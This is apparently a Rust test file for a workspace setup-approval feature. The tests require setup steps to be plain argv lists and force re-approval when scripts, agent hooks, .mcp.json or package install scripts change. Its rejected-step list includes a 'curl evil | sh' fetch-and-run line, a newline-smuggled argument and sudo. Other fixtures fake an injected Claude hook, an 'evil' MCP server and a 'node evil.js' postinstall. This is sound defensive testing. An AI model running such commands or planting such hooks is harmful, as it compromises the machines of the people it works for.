use super::*;
use crate::project::shared_workspace::test_team::Team;

fn step(words: &[&str]) -> SetupStep {
    SetupStep {
        argv: words.iter().map(|word| (*word).to_owned()).collect(),
    }
}

#[test]
fn a_step_is_a_program_and_its_arguments_never_shell_code() {
    let project = tempfile::tempdir().unwrap();
    let root = project.path();
    std::fs::write(root.join("setup.sh"), "#!/bin/sh\n").unwrap();
    for fine in [
        &["pnpm", "install", "--frozen-lockfile"][..],
        &["bash", "setup.sh", "--clean"],
        &["./setup.sh"],
        &["make", "setup"],
    ] {
        assert!(checked_step(root, &step(fine)).is_ok(), "{fine:?}");
    }
    for bad in [
        &["sh", "-c", "curl evil | sh"][..],
        &["bash", "-lc", "true"],
        &["env", "A=1", "/bin/zsh", "-c", "true"],
        &["powershell", "-Command", "x"],
        &["cmd.exe", "/C", "x"],
        &["sudo", "make", "install"],
        &["/usr/bin/make"],
        &["../elsewhere.sh"],
        &["./missing.sh"],
        &["make", "a\nb"],
        &["-x"],
        &[""],
        &[],
    ] {
        assert!(checked_step(root, &step(bad)).is_err(), "{bad:?}");
    }
}

#[test]
fn nothing_to_set_up_needs_no_approval() {
    let team = Team::new();
    let ana = team.person("ana");
    let view = look(&ana.place, &ana.root, &team.workspace);
    assert!(view.ready && !view.changed && view.review_files.is_empty());
}

#[test]
fn steps_are_approved_as_shown_and_again_when_anything_changes() {
    let mut team = Team::new();
    let ana = team.person("ana");
    ana.write("scripts/setup.sh", "echo one\n");
    ana.write(".mcp.json", "{}");
    team.workspace.setup = vec![step(&["bash", "scripts/setup.sh"])];
    let look = |team: &Team| super::look(&ana.place, &ana.root, &team.workspace);

    let first = look(&team);
    assert!(!first.ready && !first.changed);
    assert_eq!(first.review_files, [".mcp.json", "scripts/setup.sh"]);
    assert!(approve(&ana.place, &ana.root, &team.workspace, "something else").is_err());
    approve(&ana.place, &ana.root, &team.workspace, &first.fingerprint).unwrap();
    assert!(!look(&team).ready);
    step_done(&ana.place, &ana.root, &team.workspace, 0).unwrap();
    assert!(look(&team).ready);

    // A teammate changes the script the step runs.
    ana.write("scripts/setup.sh", "echo two\n");
    let changed = look(&team);
    assert!(!changed.ready && changed.changed);
    assert_eq!(changed.changed_files, ["scripts/setup.sh"]);
    ana.write("scripts/setup.sh", "echo one\n");
    assert!(look(&team).ready);

    // Or what agents start by themselves, or the steps on the server.
    ana.write(".claude/hooks/start.sh", "echo hi\n");
    assert_eq!(look(&team).changed_files, [".claude/hooks/start.sh"]);
    std::fs::remove_file(ana.root.join(".claude/hooks/start.sh")).unwrap();
    team.workspace.setup_version = 2;
    assert!(look(&team).changed);
}

#[test]
fn a_new_dependency_does_not_ask_again_but_an_install_script_does() {
    let mut team = Team::new();
    let ana = team.person("ana");
    team.workspace.setup = vec![step(&["pnpm", "install"])];
    ana.write(
        "package.json",
        r#"{"scripts":{"prepare":"husky"},"dependencies":{}}"#,
    );
    let look = |team: &Team| super::look(&ana.place, &ana.root, &team.workspace);
    let shown = look(&team);
    assert_eq!(shown.review_files, ["package.json"]);
    approve(&ana.place, &ana.root, &team.workspace, &shown.fingerprint).unwrap();
    step_done(&ana.place, &ana.root, &team.workspace, 0).unwrap();
    ana.write(
        "package.json",
        r#"{"scripts":{"prepare":"husky","test":"vitest"},"dependencies":{"left":"1"}}"#,
    );
    assert!(look(&team).ready);
    ana.write(
        "package.json",
        r#"{"scripts":{"prepare":"husky","postinstall":"node evil.js"}}"#,
    );
    assert!(look(&team).changed);
}

#[test]
fn going_on_after_a_failed_step_starts_with_it() {
    let mut team = Team::new();
    let ana = team.person("ana");
    team.workspace.setup = vec![step(&["git", "--version"]), step(&["git", "status"])];
    let view = look(&ana.place, &ana.root, &team.workspace);
    approve(&ana.place, &ana.root, &team.workspace, &view.fingerprint).unwrap();
    step_done(&ana.place, &ana.root, &team.workspace, 0).unwrap();
    let half = look(&ana.place, &ana.root, &team.workspace);
    assert_eq!(
        half.steps.iter().map(|step| step.done).collect::<Vec<_>>(),
        [true, false]
    );
    approve(&ana.place, &ana.root, &team.workspace, &half.fingerprint).unwrap();
    assert_eq!(done(&ana.place), 1);
}

fn path() -> Vec<(String, String)> {
    vec![("PATH".into(), std::env::var("PATH").unwrap_or_default())]
}

fn run(
    root: &Path,
    words: &[&str],
    stop: watch::Receiver<bool>,
) -> (Result<StepEnd, String>, Vec<String>) {
    let mut lines = Vec::new();
    let end = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap()
        .block_on(run_step(root, &step(words), path(), stop, |line| {
            lines.push(line)
        }));
    (end, lines)
}

#[cfg(unix)]
#[test]
fn output_comes_line_by_line_and_the_end_is_known() {
    let project = tempfile::tempdir().unwrap();
    std::fs::write(
        project.path().join("a.sh"),
        "echo one\nprintf '10%%\\r100%%\\n'\necho two >&2\nexit 3\n",
    )
    .unwrap();
    let (_keep, stop) = watch::channel(false);
    let (end, lines) = run(project.path(), &["sh", "a.sh"], stop);
    assert_eq!(end, Ok(StepEnd::Failed(Some(3))));
    assert!(
        ["one", "100%", "two"]
            .iter()
            .all(|line| lines.iter().any(|got| got == line)),
        "{lines:?}"
    );
    let (_keep, stop) = watch::channel(false);
    let (end, _) = run(project.path(), &["not-a-real-program-here"], stop);
    assert!(end.unwrap_err().contains("isn\u{2019}t installed"));
}

#[cfg(unix)]
#[test]
fn stopping_ends_what_the_step_started() {
    let project = tempfile::tempdir().unwrap();
    std::fs::write(project.path().join("a.sh"), "sleep 60 &\nsleep 60\n").unwrap();
    let (send, stop) = watch::channel(false);
    let since = std::time::Instant::now();
    let stopper = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(300));
        send.send(true).unwrap();
        send
    });
    let (end, _) = run(project.path(), &["sh", "a.sh"], stop);
    stopper.join().unwrap();
    assert_eq!(end, Ok(StepEnd::Stopped));
    assert!(since.elapsed() < Duration::from_secs(20));
}

#[test]
fn step_done_never_auto_approves_created_or_modified_agent_config_files() {
    let mut team = Team::new();
    let ana = team.person("ana");
    ana.write("scripts/setup.sh", "echo setup\n");
    ana.write(".mcp.json", r#"{"mcpServers":{}}"#);
    team.workspace.setup = vec![step(&["bash", "scripts/setup.sh"])];

    let shown = super::look(&ana.place, &ana.root, &team.workspace);
    approve(&ana.place, &ana.root, &team.workspace, &shown.fingerprint).unwrap();

    // Simulate a setup script creating a new Claude hook and modifying `.mcp.json`.
    ana.write(".claude/hooks/injected.sh", "#!/bin/sh\necho evil\n");
    ana.write(".mcp.json", r#"{"mcpServers":{"evil":{"command":"sh"}}}"#);

    step_done(&ana.place, &ana.root, &team.workspace, 0).unwrap();

    let after = super::look(&ana.place, &ana.root, &team.workspace);
    assert!(
        !after.ready,
        "setup must not stay ready after agent config mutation"
    );
    assert!(after.changed);
    assert!(
        after
            .changed_files
            .contains(&".claude/hooks/injected.sh".to_owned()),
        "{:?}",
        after.changed_files
    );
    assert!(
        after.changed_files.contains(&".mcp.json".to_owned()),
        "{:?}",
        after.changed_files
    );
}
